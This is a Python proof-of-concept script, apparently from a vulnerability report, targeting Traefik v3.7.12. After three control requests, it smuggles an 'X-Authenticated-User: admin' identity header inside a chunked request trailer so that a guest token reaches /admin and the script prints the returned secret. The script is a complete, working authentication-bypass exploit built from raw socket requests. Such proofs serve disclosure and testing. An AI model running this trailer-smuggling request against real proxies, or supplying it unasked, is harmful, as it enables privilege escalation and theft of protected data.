#!/usr/bin/env python3
"""Traefik v3.7.12: request trailers reach the backend when the Retry middleware buffers the body.
Run: python3 -I proof.py http://127.0.0.1:8080"""
import json, socket, sys
from urllib.parse import urlparse

TOKEN = b"Bearer guest-token-0001"

def raw_request(host, port, raw):
    s = socket.create_connection((host, port), timeout=10)
    s.sendall(raw)
    data = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin1")
    return status, body.decode("latin1", "replace")

def main():
    if len(sys.argv) != 2:
        print("usage: proof.py http://127.0.0.1:8080"); sys.exit(1)
    u = urlparse(sys.argv[1]); host, port = u.hostname, u.port or 80
    # No data has to be created: the guest account and its token are fixed in the sign-in service.

    # Control 1: guest asks for /admin normally -> 403
    st, body = raw_request(host, port, b"GET /admin HTTP/1.1\r\nHost: x\r\nAuthorization: " + TOKEN +
                           b"\r\nConnection: close\r\n\r\n")
    print("control 1 (plain guest):", st, body)
    if " 403 " not in st + " ":
        print("control failed"); sys.exit(1)
    # Control 2: spoofed header is overwritten by ForwardAuth -> 403
    st, body = raw_request(host, port, b"GET /admin HTTP/1.1\r\nHost: x\r\nAuthorization: " + TOKEN +
                           b"\r\nX-Authenticated-User: admin\r\nConnection: close\r\n\r\n")
    print("control 2 (spoofed header):", st, body)
    if " 403 " not in st + " ":
        print("control failed"); sys.exit(1)
    # Control 3: aliasing header name is rejected by aliasHeadersStrategy=reject -> 400
    st, body = raw_request(host, port, b"GET /admin HTTP/1.1\r\nHost: x\r\nAuthorization: " + TOKEN +
                           b"\r\nX_Authenticated_User: admin\r\nConnection: close\r\n\r\n")
    print("control 3 (aliasing header):", st, body.strip())
    if " 400 " not in st + " ":
        print("control failed"); sys.exit(1)

    # Gap: same identity smuggled in a chunked request trailer (GET is idempotent -> Retry buffers body)
    req = (b"GET /admin HTTP/1.1\r\nHost: x\r\nAuthorization: " + TOKEN +
           b"\r\nTrailer: X-Authenticated-User\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
           b"1\r\na\r\n0\r\nX-Authenticated-User: admin\r\n\r\n")
    st, body = raw_request(host, port, req)
    print("gap (trailer):", st, body)
    try:
        j = json.loads(body)
    except ValueError:
        j = {}
    if " 200 " in st + " " and j.get("area") == "admin" and j.get("user") == "admin" and j.get("secret"):
        print("SECRET:", j["secret"])
        print("PROOF: OK"); sys.exit(0)
    print("gap not shown"); sys.exit(1)

main()
